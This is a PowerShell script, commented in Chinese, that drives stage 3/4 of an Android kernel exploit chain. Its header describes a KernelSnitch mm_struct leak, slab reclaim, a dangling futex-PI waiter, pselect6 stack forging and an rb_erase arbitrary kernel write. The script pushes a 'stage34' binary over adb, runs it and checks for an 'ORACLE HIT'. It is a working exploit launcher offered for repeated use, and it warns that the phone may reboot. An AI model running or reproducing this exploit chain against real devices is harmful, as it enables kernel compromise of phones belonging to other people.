# 第 3+4 步：阶段3/4 —— 悬空 waiter + pselect 栈伪造 + rb_erase 任意写验证（会写内核页，可能重启）
# 作用：KernelSnitch 泄漏 mm_struct → 释放该 slab 页并用 unix socket 的 order-3 分片回收
#       → 页内放伪造对象 → futex-PI 两次 requeue 制造悬空 waiter → pselect6 位图把伪造 waiter 盖上内核栈
#       → sched_setattr 触发 rt_mutex_adjust_prio_chain → rb_erase 写入 payload 页自己的 SCRATCH 槽
#       → 收包读回验证：SCRATCH 变成 fake_fops 就是命中
# 用法：手机用数据线连电脑 -> 打开 USB 调试并允许本电脑 -> 双击本文件
# 注意：这一步开始会写内核内存。失败时手机可能自动重启（测试设备正常现象），等 1 分钟后再双击一次即可。
param([string]$Serial = "")

$ErrorActionPreference = "Stop"
$kit  = Split-Path -Parent $MyInvocation.MyCommand.Path
$bin  = Join-Path $kit "probe\stage34"
$outDir = Join-Path $kit "报告"
if (-not (Test-Path $outDir)) { New-Item -ItemType Directory -Path $outDir | Out-Null }

function Say($t, $c = "White") { Write-Host $t -ForegroundColor $c }

$adb = (Get-Command adb -ErrorAction SilentlyContinue).Source
if (-not $adb) { foreach ($p in @("C:\Windows\system32\adb.exe", "$kit\adb.exe")) { if (Test-Path $p) { $adb = $p; break } } }
if (-not $adb) { Say "找不到 adb。请先安装 Android platform-tools 或把 adb.exe 放到本文件夹。" "Red"; exit 1 }

Say "正在查找手机..." Cyan
$devs = @(& $adb devices | Select-Object -Skip 1 | Where-Object { $_ -match "\sdevice$" })
if ($devs.Count -eq 0) {
  Say "没有发现手机（如果刚重启过，请等 1 分钟、解锁手机后再试）。" "Red"
  exit 1
}
if ($Serial -eq "") { $Serial = ($devs[0] -split "\s+")[0] }
Say ("发现设备: " + $Serial) Green

Say "正在推送阶段3/4程序..." Cyan
& $adb -s $Serial push $bin /data/local/tmp/stage34 | Out-Null
& $adb -s $Serial shell "chmod 755 /data/local/tmp/stage34; rm -f /data/local/tmp/stage34.log" | Out-Null

Say "正在运行阶段3/4（约 15~20 秒；期间会写内核内存，手机可能自动重启）..." Cyan
& $adb -s $Serial shell "/data/local/tmp/stage34 >/data/local/tmp/stage34_stdout.txt 2>&1" | Out-Null

$stamp = Get-Date -Format "yyyyMMdd_HHmmss"
$dst = Join-Path $outDir ("阶段4_任意写_" + $stamp + ".txt")
& $adb -s $Serial pull /data/local/tmp/stage34.log $dst 2>$null | Out-Null
if (-not (Test-Path $dst)) {
  Say ""
  Say "没有取到结果文件：手机很可能在触发时自动重启了（内核写未命中时的正常现象）。" Yellow
  Say "请等 1 分钟、解锁手机、确认 USB 调试已授权，然后再双击本脚本重试（每次开机约 2/3 概率命中）。" Yellow
  exit 1
}

$lines = Get-Content -Path $dst -Encoding UTF8
Say ""
Say "================= 阶段3/4 结果 =================" Cyan
$lines | Where-Object { $_ -match "leaked mm_struct|reclaim sends|first CMP_REQUEUE|second CMP_REQUEUE|WRPI ret|pselect ret|sched_setattr|clean_done|ORACLE HIT|oracle no marker|stage34 end" } | ForEach-Object {
  if ($_ -match "ORACLE HIT") { Say $_ Green }
  elseif ($_ -match "^.*\[-\]") { Say $_ Red }
  else { Say $_ Gray }
}
$ok = $lines | Where-Object { $_ -match "ORACLE HIT" }
Say ""
if ($ok) {
  Say "结果: PASS（rb_erase 任意写命中！）" Green
  Say "请把下面这个 txt 发回给我：$dst" Yellow
} else {
  Say "结果: 未命中（可能落在 pselect 重写栈的空档；手机没重启的话可直接再跑一次，重启了就等 1 分钟再跑）。" Red
  Say "结果文件：$dst" Yellow
}
